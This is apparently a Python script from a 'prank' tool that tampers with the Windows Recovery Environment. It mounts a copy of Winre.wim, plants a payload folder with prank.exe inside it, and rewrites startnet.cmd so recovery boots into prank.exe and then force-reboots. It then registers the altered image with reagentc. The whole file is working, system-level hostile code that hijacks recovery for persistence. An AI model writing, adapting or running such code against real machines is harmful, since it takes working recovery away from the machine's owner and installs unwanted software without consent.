import os
import shutil
import subprocess
import sys

def log(msg):
    try:
        with open(r"C:\prank_log.txt", "a") as f:
            f.write(msg + "\n")
    except Exception:
        pass

def run(cmd):
    log("RUN: " + cmd)
    r = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    log("RC=%d OUT=%s ERR=%s" % (r.returncode, r.stdout[:500], r.stderr[:500]))
    return r.returncode

def patch_winre(payload_dir):
    """payload_dir — папка со standalone-сборкой prank.exe + assets"""
    winre = r"C:\Windows\System32\Recovery\Winre.wim"
    if not os.path.exists(winre):
        log("Winre.wim not found")
        return False

    work = r"C:\winre_work"
    mount = os.path.join(work, "mount")
    if os.path.exists(work):
        shutil.rmtree(work, ignore_errors=True)
    os.makedirs(mount, exist_ok=True)

    # копируем оригинал
    orig_copy = os.path.join(work, "Winre.wim")
    shutil.copy2(winre, orig_copy)

    # mount
    if run(f'dism /Mount-Image /ImageFile:"{orig_copy}" /Index:1 /MountDir:"{mount}"') != 0:
        log("mount failed")
        return False

    try:
        # копируем payload внутрь WIM
        dst = os.path.join(mount, "prank")
        os.makedirs(dst, exist_ok=True)
        for item in os.listdir(payload_dir):
            src = os.path.join(payload_dir, item)
            if os.path.isdir(src):
                shutil.copytree(src, os.path.join(dst, item), dirs_exist_ok=True)
            else:
                shutil.copy2(src, os.path.join(dst, item))

        # подменяем startnet.cmd
        startnet = (
            "@echo off\r\n"
            "wpeinit\r\n"
            "echo Initializing recovery environment...\r\n"
            "timeout /t 2 >nul\r\n"
            "start /wait X:\\prank\\prank.exe --recovery\r\n"
            "shutdown /r /t 0\r\n"
        )
        with open(os.path.join(mount, r"Windows\System32\startnet.cmd"), "w") as f:
            f.write(startnet)
    finally:
        # commit
        if run(f'dism /Unmount-Image /MountDir:"{mount}" /Commit') != 0:
            log("commit failed")
            return False

    # регистрируем как recovery image
    if run(f'reagentc /setreimage /path "{orig_copy}" /target C:\\Windows') != 0:
        log("setreimage failed")
        return False

    return True
